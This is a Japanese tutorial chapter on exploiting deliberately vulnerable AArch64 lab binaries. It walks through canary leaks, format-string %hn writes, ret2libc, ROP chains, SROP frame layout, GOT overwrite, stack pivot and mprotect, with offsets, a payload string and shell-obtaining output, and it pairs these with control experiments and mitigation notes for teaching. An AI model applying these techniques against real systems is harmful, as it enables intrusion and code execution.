# AArch64（ARM64）攻略ガイド（第5章）

> [← README.md](../README.md) ｜ [目次](../README.md#目次) ｜ [x86_64（第4章）](./x64.md) ｜ [クロスビルド・qemu（付録D）](./cross_qemu.md) ｜ [一覧・失敗集（付録A〜C）](./appendix.md)

## 5. AArch64（ARM64）版を攻略する

> ⚠️ **この章のアドレスはビルド依存**: 下に出てくる `0x400xxx` / PIE オフセットは、この箱で `make aarch64` したバイナリの実測値である。gcc やリンカ、ソースの追加で動くため、自分の環境で確かめるときは `nm hello_aarch64 | grep gadget_`、PIE 側は `readelf -s hello_aarch64_pie | grep gadget_` で引き直すこと。
>
> 🎯 **この章の前提・到達目標**: 前提は `§0`〜`§4` と `make aarch64` の実行環境。到達目標は ① x86_64 との ABI 差（`x30` 経由の `ret`、SP 16 バイト整列、prologue の `stp x29, x30` 配置）を説明できる、② `Lv1`〜`Lv23` を環境や緩和策と結び付けて読める。
>
> 🗺️ **節番号（`5.x`）と段階 ID（`LvN`）の索引**: `5.x` は本章の見出し順、`LvN` は `--level` の引数であり両者は別番号（例: `5.19 = Lv14`、`5.24 = Lv19`。一覧は [5.27](#527-段階の対応表aarch64)）。
> - **基礎・対照（Lv1〜Lv4, Lv7〜Lv9）**: [Lv1](#51-main-単体では取れない)（[5.1](#51-main-単体では取れない)〜[5.4](#54-scanfs-は空白で切る実測で踏んだ罠)） / [Lv2](#513-lv2-の対照実験-固定アドレスを殺しているのは-pieaslr-ではない) / [Lv3](#511-lv3-の対照実験-nx-が止めるのはスタック上のコード) / [Lv4](#56-lv4-既定防御フルでは届かないカナリアで-abort) / [Lv7](#510-lv7-ret2winwin-を戻り先にするだけ) / [Lv8](#514-lv8-溢れないを長さで示す) / [Lv9](#515-lv9-グローバル変数に置くとカナリアは付かないが戻り先にも届かない)
> - **書式・`read` リーク系（Lv5, Lv6, Lv10, Lv12, Lv15, Lv19, Lv22）**: [Lv5](#57-lv5書式文字列は-x86_64-と同じ流れで通る) / [Lv6](#59-lv6read0-buf-512-canary-を漏らして戻しx30-から-pie-を漏らして陥落) / [Lv10](#512-lv10-libc-を漏らして-ret2libc) / [Lv12](#517-lv12-書式文字列の書き込みhn) / [Lv15](#520-lv15-got-書き換え部分-relro) / [Lv19](#524-lv19-s-で任意の場所を読む) / [Lv22](#529-lv22-fortify_source-が止めるもの)
> - **ROP・総当たり・応用（Lv11, Lv13, Lv14, Lv16〜Lv18, Lv20, Lv21, Lv23）**: [Lv11](#516-lv11-rop-チェーン) / [Lv13](#518-lv13-fork-サーバの-canary-総当たり) / [Lv14](#519-lv14-sroprt_sigreturn) / [Lv16](#521-lv16-フレームポインタ経由のスタックピボット) / [Lv17](#522-lv17-mprotect-で-nx-を実行時に外す) / [Lv18](#523-lv18-pie-の下位-2-バイトだけ書き換える) / [Lv20](#525-lv20-静的リンクlibc-無しで-syscall-を直に組む) / [Lv21](#526-lv21-ret2dlresolvelibc-を漏らさず-system-を解決させる) / [Lv23](#530-lv23-範囲検査の無い添字cwe-129)

ARM のサーバ・Apple Silicon・スマホは AArch64 なので、同じ題材を ARM で動かすと**攻撃の形が変わる**。ここは付録ではなく本文として扱う。x86_64 と同じ並びで Lv1〜Lv6 と番外を揃え、そのうえで ARM だけの拡張（Lv10〜Lv21）と FORTIFY の段階（Lv22）・整数インデックス（Lv23）を足してある。段階の対応は 5.27 の表を見てほしい。実測環境は Ubuntu 26.04 / gcc 15.2 / aarch64。

```console
$ make aarch64                      # hello_aarch64 をビルド（x86_64 ホストではクロス compiler ＋ qemu-aarch64。付録D.2参照）
$ /usr/bin/python3 exploit_aarch64.py --level Lv1
uid=1001(takano32) ...
aarch64
PWNED_AARCH64_LV1
```

### 5.1. `main` 単体では取れない

AArch64 の gcc は各関数（`main` や `vuln`）のフレーム先頭 `[sp]`, `[sp+8]` に保存 x29/x30 を置き、`buf` を `sp+0x10` から上に取る（`hello_aarch64` の `vuln` では `stp x29, x30, [sp, #-272]!`、[`hello.c`](../hello.c) 単体の `main` でも同じ向き）。上方向に溢れる `scanf` では、まず**呼び出し元**の保存ペアに届く。`main` の呼び出し元は libc の `__libc_start_call_main` で、そこは戻らず `exit()` するため、x30 を潰しても PC は取れない。

実測: `hello_vuln` に 300 / 600 / 5000 バイトを食わせても正常終了し、**20000 バイトで初めて SIGSEGV**。

### 5.2. だから 1 段かます

`main` から `vuln()` を呼ぶ形（[`hello_aarch64.c`](../hello_aarch64.c)）にすると、`vuln` の溢れが `main` の保存 x30 を書き換え、`vuln → main` と戻った後の `ret` で PC を奪える。オフセットは **264**（`buf` 256 + `main` の保存 x29 8）で、数字は x86_64 と同じ。

### 5.3. `ret` は x30 を見る

x86 の `ret` はスタックから飛び先を pop するが、AArch64 の `ret` は **x30（LR）** へ分岐する。ROP を繋ぐには x30 を更新するガジェットが要る。教材では [`gadgets_aarch64.S`](../gadgets_aarch64.S) に `ldp x0, x30, [sp], #16 ; ret` を置き、1 個で「引数 + 飛び先」を同時に設定できるようにした。

### 5.4. `scanf("%s")` は空白で切る（実測で踏んだ罠）

libc の `system` は `base + offset` で `0x40000009bf90` のようになり、**3 バイト目が `0x09`（タブ）**。`scanf("%s")` はここで入力を切るので、アドレスの上位が 0 で埋められて `0xbf90` に飛んで SIGSEGV する。x86 の exploit でも `0x0a` を避けるのは定番だが、AArch64 の libc アドレスは `0x09` を踏みやすい。

回避策としてこの教材では libc を使わず、バイナリ内の固定アドレス `gadget_exec_cmd`（`execve("/bin/sh", {"/bin/sh","-c",cmd}, NULL)`）へ飛ばしている。ペイロードに埋めるアドレスは、空白バイトを含まないものを選ぶこと。

### 5.5. 緩和策は同じように効く

`make aarch64` は Canary / NX / PIE を外した版。デフォルト防御のままでは x86_64 版と同じくリーク口が無いと詰まる。PAC（ARMv8.3）や BTI が有効な環境では、さらに別の壁が増える。

### 5.6. Lv4: 既定防御フルでは届かない（カナリアで abort）

`hello_aarch64_prot` は [`hello_aarch64.c`](../hello_aarch64.c) を**既定の緩和策のまま**ビルドしたもの。`checksec` の実測は Full RELRO / Canary / NX / PIE。Lv1 と同じペイロード（264 バイト + 固定ガジェット）を送っても、`vuln` から戻るときにカナリアの検査で止まる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 4
[*] exit status = -6
*** stack smashing detected ***: terminated
[*] Lv4: 乗っ取り不可（カナリアで abort）
NO_PWN_ALL_MITIGATIONS_AARCH64
RESULT: Lv4 PASS
```

この段階の「成功」は**落とせないこと**。台帳の marker は `NO_PWN_ALL_MITIGATIONS_AARCH64` で、`verify.sh` はその文字列が出力に出たかで判定するので、攻撃が通らない段階でも成功時に 1 行出す（判定を終了コード任せにすると、失敗を検出しない段階が PASS し得る）。ここを崩すにはリーク口が要る、というのが 5.7 以降の話。

### 5.7. Lv5（書式文字列）は x86_64 と同じ流れで通る

`printf(buf)` 版（[`hello_aarch64_fmt.c`](../hello_aarch64_fmt.c)、デフォルト防御フルのまま）は、位置指定で必要な 2 個だけ取れる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 5
[+] canary=0x321f9b48bb3b9500 pie=0xc4eeb1500000 win=0xc4eeb1501084 (attempt 1)
uid=1001(takano32) ...
PWNED_AARCH64_LV5
```

- カナリアは `%41$p`（`buf+256`）、戻り先は `%43$p`（`buf+272` = `main+0xc`）。`%42$p` は x29
- 連番 `%p` を 60 個並べる必要はない。ペイロードは `%41$p.%43$p` の 11 バイトで済む（実測 10/10 成功）
- そこから PIE ベースを引いて、`gadget_exec_cmd` に飛ばす
- カナリアもアドレスも `scanf("%s")` を通るので、空白バイトが混ざったら**プロセスごと引き直す**。リークと本番は同一プロセスで行う（カナリアも PIE もプロセス固有）

### 5.8. ガジェットのオフセットは 0x0a / 0x0b を避ける

PIE ベースはページ境界なので、オフセットの下位 2 バイトがそのままアドレスに出る。`0xa08` は 2 バイト目が `0x0a`、`0xb08` は `0x0b` で、どちらも空白文字。`gadgets_aarch64.S` では `.space 0x64c` を挟んで、非 PIE 版 `0xe14` / PIE 版 `0x1290` に置いてある。x86 で `0x0a` を避けるのと同じ話だが、ARM は `0x0b`（VT）も食らう（現実の入力パーサでも改行や空白の除外が同種のペイロード制約になる）。
また [`hello_aarch64_fmt.c`](../hello_aarch64_fmt.c) の `printf(buf)` は **CWE-134**（情報漏えい CWE-125 → 権限昇格/RCE、例: wu-ftpd CVE-2000-0573）の縮図で、実環境ではクラッシュ（DoS）だけでなく秘密値窃取と制御奪取の入口になる。

### 5.9. Lv6（`read(0, buf, 512)`）: canary を漏らして戻し、x30 から PIE を漏らして陥落

フレームは `buf = sp+8`、カナリア `sp+264`、保存 x29 `sp+272`、x30 `sp+280`。buf からのオフセットは 256 / 264 / 272。実測はこうなった（`hello_aarch64_read`、送った長さ → echo 長 → 漏れた量）。

| 送信 | echo | 漏れ | 観測 |
| ---: | ---: | ---: | --- |
| 10 | 11 | 0 | 隣のバイトが `0x00` で止まる |
| 256 | 257 | 0 | カナリアの LSB が `0x00` なので止まる |
| 257（LSB を `0x41` に） | 271 | **13** | カナリアの 7 バイト + x29 の先頭 6 バイト（`[stack]`） |
| 264 | 271 | 6 | x29 = スタックポインタ（`maps` の `[stack] rw-p` と一致） |
| 288 | 295 | 6 | x30 の先 = libc（`maps` の `libc.so.6 r-xp` と一致） |
| 512 | 513 | 0 | 次のバイトが `0x00` |

カナリアの LSB は `0x00` と分かっているので、257 バイト送って 7 バイト漏らせば**カナリア全 8 バイトを復元できる**。さらに 257 バイトを `0x00` 終端で送り直すとカナリアが元に戻り、その後の上書き（カナリアは正しい値）で **abort せずに正常終了する（5 回連続で exit 0 を確認）**。つまり「漏らして戻せる」ので、カナリアは越えられる。

ここで一度つまずいた。`puts` は buf の後ろを続けて読むが、**x29 の上位 2 バイトが `0x0000` なので必ず x29 の途中で止まり、x30（PIE の戻り先）には届かない**。x30 の下位 2 バイトを総当たりする案が 16 通り全滅したのはこれが理由だった。

解き方は「漏らすときだけ LSB を非ゼロにする」だった。順番はこうなる。

1. 257 バイト（LSB を `0x41`）で canary[1..7] を漏らす
2. 272 バイト送るとき、LSB は `0x41` のまま（非ゼロ）、canary[1..7] は本物、x29 は `B`×8 で埋める → `puts` が x29 を越えて **x30（`main+0xc` = PIE）まで届く**
3. 257 バイトを `0x00` 終端で送って canary の LSB を戻す（カナリアは正規化される）
4. canary を保ったまま x30 を `gadget_exec_cmd` に差し替える → `execve`

`read()` は空白文字の制約が無いので、`scanf("%s")` 版のようにアドレスの引き直しは要らない。実測は1回目で決まり、`py=0xc21479f70000` から `PWNED_AARCH64_LV6` が出て exit 0。Lv6 も x86_64 版と同じく「リークして乗っ取る」段階として成立する。

### 5.10. Lv7: ret2win（`win()` を戻り先にするだけ）

[`hello_aarch64_win.c`](../hello_aarch64_win.c) は `system("id; uname -m; echo PWNED_RET2WIN_AARCH64")` を呼んで `_exit(0)` する `win()` を持つ。カナリアと PIE を外してビルドしてあるので `win` のアドレスは固定（`checksec` の実測は Partial RELRO / Canary 無し / NX / No PIE）。やることは Lv1 と同じで、264 バイトのあとに `p64(win)` を置くだけ。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 7
[+] Starting local process './hello_aarch64_win': pid 2863350
uid=1001(takano32) ...
aarch64
PWNED_RET2WIN_AARCH64
```

`win` のアドレスに空白バイト（`0x09`〜`0x0d`, `0x20`）が入ると `scanf("%s")` がそこで切れるので、段階は `clean()` で検査してから送り、汚れていたら「ガジェットのアドレスに空白バイトが入っている」で失敗にする。`win` から戻る先は無いので、関数の中で `_exit(0)` して終わる。

PIE が有効なら `win` のアドレスも毎回変わるので、結局リークが要る（第4章の番外編と同じ話）。

### 5.11. Lv3 の対照実験: NX が止めるのは「スタック上のコード」

Lv3 は「NX 有効でも .text のガジェットなら通る」だけでは、NX が何を止めるのかが見えない。そこで同じペイロードをスタック上のコードに向けて撃ち、`-z execstack` 版と `_nx` 版を並べる。

`gadgets_aarch64.S` に `gadget_jmp_sp`（`mov x16, sp ; br x16`）を置いた。`main` の epilogue 直後の sp は `buf+272` なので、ペイロードの 272 バイト目からコードを置けばアドレスを一切知らなくても飛べる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 3
[*] gadget_jmp_sp = 0x400788  shellcode = 55 バイト
[*] execstack: exit=0 マーカー=あり
[*] nx: exit=-11 マーカー=なし
[*] Lv3 対照: execstack は実行できて、NX は SIGSEGV で止める
RESULT: Lv3 PASS
```

シェルコードは `write(1, "PWNED_STACK_AARCH64", 19)` して `exit(0)` するだけの 55 バイト。ここにも aarch64 らしい制約が出ていて、`scanf("%s")` は空白文字で入力を切るので、命令のバイトに `0x09`-`0x0d` / `0x20` を含められない。`mov x0, #1` は `0xd2800020` で LSB が `0x20`、`mov x8, #93`（exit）は `0xd2800ba8` で `0x0b` を含むため、そのままでは書けない。そこで `eor x0, x0, x0` + `add x0, x0, #1` で 1 を作り、exit は write で使った `x8=64` に `add x8, x8, #29` して 93 にしている。

### 5.12. Lv10: libc を漏らして ret2libc

x86_64 版の Lv3 は「NX があるので libc に落とす」だった。aarch64 版でも同じところまで行ける。`hello_aarch64_read`（防御フル）から 3 種類のリークを取って、`system("...")` を呼ぶ。

1. 257 バイトで canary[1..7] と saved `x29` を同時に漏らす（13 バイト）。saved `x29` は呼び出し元 `main` のフレームポインタ（`vuln_sp+288`）であり、`buf=vuln_sp+8` に対して **buf = saved x29 - 280** になる（`vuln` 自身の `[sp+272]` の保存スロットと混同しない）
2. 272 バイトで x30（PIE）を漏らす
3. 288 バイトで `buf+288`（main の保存 x30 = libc の戻り先）を漏らす
4. `gadget_set_x0` で `x0 = cmd_lv10`（`.data` のコマンド文字列）, `x30 = system` にして `system(cmd)` を呼ぶ

```console
$ /usr/bin/python3 exploit_aarch64.py --level 10
[+] canary=001505e207f96657 pie=0xb9a224280000 libc=0xfc08d7670000 buf=0xffffef7e97a8 (attempt 1)
uid=1001(takano32) ...
aarch64
PWNED_LIBC_AARCH64_LV10
```

実際に libc ベースが `/proc/<pid>/maps` の実測値と一致した（`0xfc08d7670000`）。ここで2つ、aarch64 固有の話が出る。

- **戻り先の 16 バイト境界**。`vuln` の epilogue 直後の sp は `buf+280` で、16 バイト境界に乗っている。`gadget_set_x0`（`ldp x0, x30, [sp], #16`）をそのまま使えば `system` も境界どおりに呼べる。境界から 8 ずれている場面向けに `gadget_set_x0_aligned`（`ldp x0, x30, [sp, #8]!`）も置いてある
- **libc のオフセットは環境依存**。`buf+288` に残る戻り先は、この箱の libc では `__libc_init_first+0x9c`（`0x22f1c`）。PoC はこの値を定数で持ち、libc ベースがページ境界に乗らなければ「合っていない」と明示して失敗する

`system` から戻る先は用意していないので、コマンド実行後にプロセスは SIGBUS で落ちる。マーカーが出たことで乗っ取りを判定している。

### 5.13. Lv2 の対照実験: 固定アドレスを殺しているのは PIE（ASLR ではない）

Lv2 は「ASLR 有効でも同じペイロードで通る」だが、それだけだと ASLR が何に効くのか分からない。PIE だけを有効化した `hello_aarch64_pie` を足して、同じ固定アドレスを撃ち比べる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 2
[*] 固定アドレス 0x400e4c を両方に撃つ
[*] no-pie: exit=0 乗っ取り=成功
[*] pie: exit=-11 乗っ取り=失敗
[*] Lv2 対照: ASLR 有効でも No PIE なら固定アドレスで届く。PIE なら届かない
RESULT: Lv2 PASS
```

差は `-fPIE -pie` の1点だけ（`-fno-stack-protector -z execstack` は両方に付く）。PIE 版では `gadget_exec_cmd` のオフセットが `0x1290` になり、実行時のアドレスはベース + `0x1290`。ベースは毎回変わるので、固定の `0x400e4c` は存在しないアドレスを指して SIGSEGV になる。**実行ファイルのコードのアドレスを動かしているのは PIE であって、ASLR は「PIE を動かしてよい」と許可しているだけ** —— この切り分けが要点。

**「ASLR は PIE のときだけ効く」ではない。** ASLR は Non-PIE の実行ファイルでもスタック・libc・ヒープを毎回動かす（Lv2 自身が、Non-PIE のまま ASLR 有効で libc のベースが動くことを使っている。Lv13 の fork サーバが同じベースを使い回せるのは、動くのが fork をまたいだときだけだから）。Non-PIE で固定なのは**実行ファイル自身の `.text` / `.data`** だけ。

### 5.14. Lv8: 「溢れない」を長さで示す

安全版は「落ちない」だけだと根拠が弱いので、実際に何文字読まれたかを出させている。`scanf("%255s")` は最大 255 文字で切り詰めるので、300 バイト流しても `len=255` で止まり、残りは次の `scanf` が読む。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 8
[*] 300 バイト -> exit=0 読み取り ['len=255', 'len=45'] 切り詰め=あり
[*] 4096 バイト -> exit=0 読み取り ['len=255' ×16, 'len=16'] 切り詰め=あり
[*] Lv8: scanf("%255s") は必ず 255 文字で止まる
RESULT: Lv8 PASS
```

4096 バイトなら 255 × 16 + 16 に分割される。`buf[256]` に対して書かれるのは常に 255 + NUL なので、リターンアドレスにもカナリアにも届かない。ループを抜けたあとの `scanf` の戻り値も出していて、EOF では `-1` になる。

### 5.15. Lv9: グローバル変数に置くとカナリアは付かない（が、戻り先にも届かない）

> **3アーキとも `-fstack-protector-strong`（Ubuntu 既定）でビルドしている**（`Makefile`）。スタック上に配列やアドレス取得変数が無く `gbuf[256]` が `.bss` にあるため、`hello_aarch64_global` / `x64/hello_global` / `hello_armhf_global` のいずれも `checksec` は `canary:no` となる。300/4096 バイトの溢れは `.bss` に進むだけで**フレームには触れない**ため、「カナリアはスタックフレームを守る仕組みで、グローバル配列には付かないし対象外」という結論を3アーキ共通で確かめられる（T119）。

[`hello_aarch64_global.c`](../hello_aarch64_global.c) は `buf` を `static char buf[256]`（.bss）に移しただけの版。`checksec` の実測は Canary 無し・PIE 有効。**カナリアが守るのはスタックフレームの戻り先**なので、フレームの外にある `.bss` の配列は対象外になる。

ここで「カナリアは配列にだけ付く」と覚えると `-fstack-protector-strong`（Ubuntu の既定）を取り違える。この箱（aarch64・gcc 15.2.0）で関数ごとに `tpidr_el0` / `__stack_chk_fail` の有無を数えた実測:

| フラグ | 配列を持つ関数 | アドレスを取ったスカラ | 素の関数 | 全関数 |
| --- | :---: | :---: | :---: | :---: |
| `-fstack-protector` | ○ | × | × | × |
| `-fstack-protector-strong`（Ubuntu 既定） | ○ | **○** | × | × |
| `-fstack-protector-all` | ○ | ○ | ○ | ○ |

つまり強さは 3 段階で、**`-strong` は「配列」ではなく「アドレスを取ったオブジェクト」に付く**（本教材の題材はどれも配列なので、`-strong` でも同じように付く）。

ただし溢れるのは .bss の中なので、スタック上の戻り先には届かない。実測（`./hello_aarch64_global` に `A` を流す）は 300 / 1024 / 2048 バイトが exit 0、4096 / 5000 / 20000 バイトが SIGSEGV。落ちるのは戻り先を書き換えたからではなく、.bss の先を壊したから。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 9
[*] exit status = 0（0 が期待値）
GLOBAL_NO_CANARY_AARCH64
RESULT: Lv9 PASS
```

この段階も「落ちないこと」が成功で、marker は `GLOBAL_NO_CANARY_AARCH64`。同じ題材でも x86_64 版は 5000 バイトまで exit 0、20000 バイトで `malloc(): corrupted top size`（ヒープ検査で abort）と、壊れ方がアーキで違う。「カナリアが無い＝即乗っ取り」ではなく、**隣に何を置くか**で危険度が決まる、というのがこの段階の主張。

### 5.16. Lv11: ROP チェーン

Lv1〜Lv6 は「全部やってくれる固定ガジェット」に飛ばしているだけだった。ここではガジェットを繋いで `execve("/bin/sh", argv, NULL)` を自分で組み立てる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 11
[*] chain = 336 バイト / ガジェット 0x400790 0x4007a0 0x4007a8 0x4007b0 0x4007b8
uid=1001(takano32) ...
aarch64
PWNED_ROP_AARCH64_LV11
```

**aarch64 の ROP は x86 と形が違う。** `ret` は `x30` に飛ぶので、各ガジェットは「設定したいレジスタ」と「次に飛ぶ先（x30）」の 2 ワードをスタックから取る形になる。`ldp x0, x30, [sp], #16 ; ret` を並べるだけで、x86 の `pop rdi ; ret` を並べるのと同じことができるが、x30 を更新し忘れると1個目で止まる。チェーンはこうなる。

- `gadget_set_x0` → x0 = `/bin/sh`
- `gadget_set_x1` → x1 = argv（`.data` の `argv_rop`）
- `gadget_set_x2` → x2 = NULL
- `gadget_set_x8` → x8 = 221（`__NR_execve`）
- `gadget_syscall` → `svc #0`

**防御側の対策**: `hello_aarch64` は検証用の `-fno-stack-protector -no-pie` ビルドであるため `.text` 内の固定ガジェットを繋げる。通常の `-fPIE -pie` と `-fstack-protector-strong` を有効化すれば固定ガジェット依存と戻り先改ざんを防げる。

### 5.17. Lv12: 書式文字列の書き込み（`%hn`）

Lv5 はリークだけだった。こちらは書く側で、`%hn` を使って戻り先（vuln の保存 x30）を `gadget_exec_cmd` に書き換える。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 12
[+] buf=0xffffe7a0c708 pie=0xb1dda6df0000 tgt=0xb1dda6df10c4 fmt=b'%4292c%17$hn%38427c%18$hn%2814c%19$hn' (attempt 1)
uid=1001(takano32) ...
PWNED_AARCH64_LV12 OK
```

- `%42$p` が saved `x29`（`main` の FP = `vuln_sp+288`）、`%43$p` が戻り先。`buf = vuln_sp+8` なので **buf = saved x29 - 280**（gdb・逆アセンブルで確認）
- buf+0 が arg 9 なので、buf+64 に置いたポインタは arg 17。戻り先 `buf+272` を 2 バイトずつ 3 回書く
- **Full RELRO なので GOT は狙えない**。書けるのはスタック上の戻り先だけ、という制約がそのまま出る
- 書く値は昇順に並べないと `%c` の幅が負になる。上位 2 バイトは `0x0000` のままなので触らない

### 5.18. Lv13: fork サーバの canary 総当たり

`fork()` するサーバを1つ足した（[`hello_aarch64_fork.c`](../hello_aarch64_fork.c)、デフォルト防御フル）。子は fork で作られるので **canary が毎回同じ値**になり、「間違えると落ちる／当たれば落ちない」だけで 1 バイトずつ確定できる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 13
[+] canary=005e5b4299b75760 試行=[95, 92, 67, 154, 184, 88, 97] 合計=777
[*] 回収した値で通す=True / 誤った値で落ちる=True
RESULT: Lv13 PASS
```

- LSB は `0x00` と分かっているので 7 バイト、平均 128 回/バイト。実測は 700〜1300 回で、1 秒かからない
- 入力は「長さ 2 バイト + 本体」のバイナリ。テキスト行にすると `strcpy` / `fgets` が NUL で切れて、canary の `0x00` を書けないため
- 判定は親が出す `child exit 0` / `child signal 6`。子の `child ok` は canary 検査より前に出るので使えない
- サーバ側は `prctl(PR_SET_DUMPABLE, 0)` を入れている。この箱は `core_pattern` が apport へのパイプで、落ちるたびに 1 秒かかり、総当たりが現実的な時間で終わらない（実測 1.14 秒 → 0.002 秒）

### 5.19. Lv14: SROP（rt_sigreturn）

aarch64 は syscall 番号が x8 なので、`x8 = 139`（`__NR_rt_sigreturn`）で `svc #0` すると、カーネルが sp の指す `rt_sigframe` から全レジスタを復元する。1回の `svc` で x0/x1/x2/x8/pc をまとめて設定できるので、ガジェットが1個も無くても execve まで持っていける（原論文: **Erik Bosman & Herbert Bos, "Framing Signals — A Return to Portable Shellcode", IEEE S&P 2014**, DOI `10.1109/SP.2014.23`）。

題材は [`hello_aarch64_big.c`](../hello_aarch64_big.c)（`read(0, buf, 8192)`。Lv6 の 512 ではフレームが入らない）、入口は `gadget_sigreturn`（`mov x8, #139 ; svc #0`）。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 14
[+] pie=0xb27ed4ab0000 sp=0xffffcb3bbc70 frame=4680 バイト (attempt 1)
uid=1001(takano32) ...
aarch64
PWNED_ROP_AARCH64_LV14 OK
```

ここは2箇所で詰まったので、確定した配置を残しておく。

- **sigcontext はフレーム先頭から 304**。`ucontext` の大きさを 168 と覚えていると全体が 8 バイトずれる。ずれた状態でも「pc だけは合ってしまう」ので、`si_addr` が設定値と一致するのに `SEGV_ACCERR` になる、という紛らわしい壊れ方をする
- **予約域の先頭付近に `fpsimd_context` が要る**。`__reserved[4096]` をゼロで埋めるだけでは足りず、フレーム先頭から 592 の位置に magic `0x46508001` / size 528 のレコードを置く必要がある。無いとカーネルは不正なフレームとして SIGSEGV にする

確定した配置はこう。

| オフセット | 中身 |
| --- | --- |
| +304 | `sigcontext.fault_address` |
| +312 | `regs[0..30]`（x0 が +312、x30 が +552） |
| +560 | `sp` |
| +568 | `pc` |
| +576 | `pstate` |
| +584 | `__reserved[4096]` の先頭。+592 に `fpsimd_context`（magic `0x46508001`, size 528） |

**防御側の対策（SROP）**: `rt_sigreturn` はシグナル文脈用の正規 syscall であるため NX/RELRO 単体では止まらない。基本はスタック溢れ自体（カナリア・境界検査）を塞いで偽フレームへ飛ばさないこと、加えて seccomp 等でのシステムコール制限が有効。

この配置は推測ではなく、**カーネルが実際に積んだフレームをダンプして確定した**。[`sigframe_dump.c`](../sigframe_dump.c) が `SIGUSR1` のハンドラで `ucontext` から 128 バイト戻った位置（= フレーム先頭）を 4608 バイト保存し、予約域のレコードを舐められる。`&uc_mcontext - uc = 176` が出るので、`128 + 176 = 304` が sigcontext の位置だと分かる。

**いまは通っている**（ネイティブ aarch64 で `RESULT: Lv14 PASS`、verify の10回集計も 10/10）。qemu 越しだけは SKIP にする（qemu が合成するフレームはカーネルのものと別物なので、SROP の成立を qemu では検証しない）。分かったことはこう。

- `rt_sigreturn` 自体は成功している。strace で `rt_sigreturn({mask=[]}) = 0` が出る
- フレームは 4680 バイト（ucontext 584 ＋ `__reserved[4096]`）で組む。位置は上の表のとおり **sp = +560 / pc = +568 / pstate = +576**（この3つを 1 つずつ間違えると SIGSEGV になる。実際、`si_addr` が設定した pc と一致したことで pc の位置が裏取れた）
- `__reserved[4096]` をゼロで埋めるだけでは足りず、+592 に `fpsimd_context`（magic `0x46508001`, size 528）を置いて初めて通る
- pwntools の `SigreturnFrame(kernel="aarch64")` は **600 バイト**で、レジスタの位置はこの表と**同じ**（`pwnlib/rop/srop.py` の表が `x0: 312` / `x30: 552` / `sp: 560` / `pc: 568` / `magic: 592`）。サイズが小さいので `__reserved` と `fpsimd_context` は入らず、そのままでは足りない——位置がずれているわけではない（実測で確認）

### 5.20. Lv15: GOT 書き換え（部分 RELRO）

Lv12 の題材は Full RELRO なので、GOT は起動時に読み取り専用に固められていて書けなかった。`-Wl,-z,relro,-z,lazy` でビルドした版（[`Makefile` の `hello_aarch64_fmt_lazy` 定義](../Makefile)）にすると **Partial RELRO** になり、GOT が書ける状態で残る。Ubuntu の gcc は既定で `-z now` を渡すので、`-z lazy` を明示しないと Full RELRO のままになる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 15
[+] pie=0xb2d6a9350000 libc=0xfd6da65c0000 printf@got=0xb2d6a9370030 system=0xfd6da660bf90 (attempt 1)
uid=1001(takano32) gid=1001(takano32) groups=...
```

- リークは3つ。`%41$p` が canary、`%43$p` が `main+0xc`（PIE）、**`%45$p` が libc の戻り先**（`__libc_init_first+0x9c`、Lv10 で測った `0x22f1c` と同じ）
- `printf@got` を `system` に 3 ハーフワードで書き換える。上位 2 バイトは 0 のままなので触らない
- 次の `printf(buf)` が `system(buf)` になる。`scanf("%s")` は空白で切るので、コマンドは `id` のような1語にする
- 判定は echo ではなく `uid=` で行う（Lv10 で一度ここを間違えた）

**Full RELRO の陰性対照も同じ段階で回しています**: 同じペイロードを `hello_aarch64_fmt`（Full RELRO、1 フラグ違い）に撃つと GOT が読み取り専用なので `%hn` が SIGSEGV になり、シェルは取れません（実測: `シェルが取れた=False`）。x64 の Lv15（部分 RELRO 対 Full RELRO 対照）と同じ切り分けです（armhf の Full RELRO 対照は静的テスト [`tests/test_relro_control.py`](../tests/test_relro_control.py) で確認）。

### 5.21. Lv16: フレームポインタ経由のスタックピボット

`main → outer → middle → vuln` の4段にして、`vuln` の `read` を 72 バイトに絞った（[`hello_aarch64_pivot.c`](../hello_aarch64_pivot.c)）。`buf[64]` に対して 72 バイトなので、**保存 x30（戻り先）には届かず、`middle` の保存 x29 だけが壊れる**。

その状態で `middle` が戻ると、偽の x29 がレジスタに読み込まれたまま `outer` に入る。`outer` は `alloca` を使っているので epilogue が `mov sp, x29` になっており、ここで sp が2段目のチェーン（`.bss` の `stage`）へ移る。あとは `stage` に置いた ROP チェーンが走る（**防御側の対策**: 境界検査と `-fstack-protector-strong` + `-fPIE -pie`、さらに ARM PAC 等の CFI によりフレーム連鎖の乗っ取りを抑止できる）。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 16
[*] stage = 0x4204c0
uid=1001(takano32) ...
aarch64
PWNED_ROP_AARCH64_LV16
```

x86 の `leave; ret`（`mov rsp, rbp`）に近いが、aarch64 は `ldp x29, x30, [sp], #N` で FP と戻り先を同時に復元するので、**壊す場所が1フレーム手前になる**。`vuln` の保存 x29 ではなく `middle` の保存 x29 を狙う、という差分がそのまま出る。

ここでも1つ踏んだ。`.bss` の `stage` が `0x...d8`（8 バイト境界）だと、`mov sp, x29` の直後の `ldp` が **`SIGBUS`（`BUS_ADRALN`）** で落ちる。aarch64 は SP をベースにしたアクセスで 16 バイト境界を要求するので、配列を `__attribute__((aligned(16)))` にしてある。

### 5.22. Lv17: mprotect で NX を実行時に外す

Lv3 は「NX があるとスタックのコードは動かない」で終わった。**NX がカーネルの機構である以上、カーネルが許せば実行時に外せる**（PaX MPROTECT・SELinux の `execmem`・macOS の Hardened Runtime のように `mprotect(PROT_EXEC)` を拒否する環境では外せない。歴史の節で挙げたのと同じ防御）。ROP で `mprotect(page, 0x1000, PROT_READ|PROT_WRITE|PROT_EXEC)` を呼べば、その後のスタックは実行可能になる。題材は Lv6 と同じ `hello_aarch64_read` をそのまま使う（防御フルのまま）。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 17
[+] page=0xfffff7d43000 pie=0xbc5677240000 sc=0xfffff7d43fe0 (attempt 1)
uid=1001(takano32) ...
aarch64
PWNED_MPROTECT_AARCH64
```

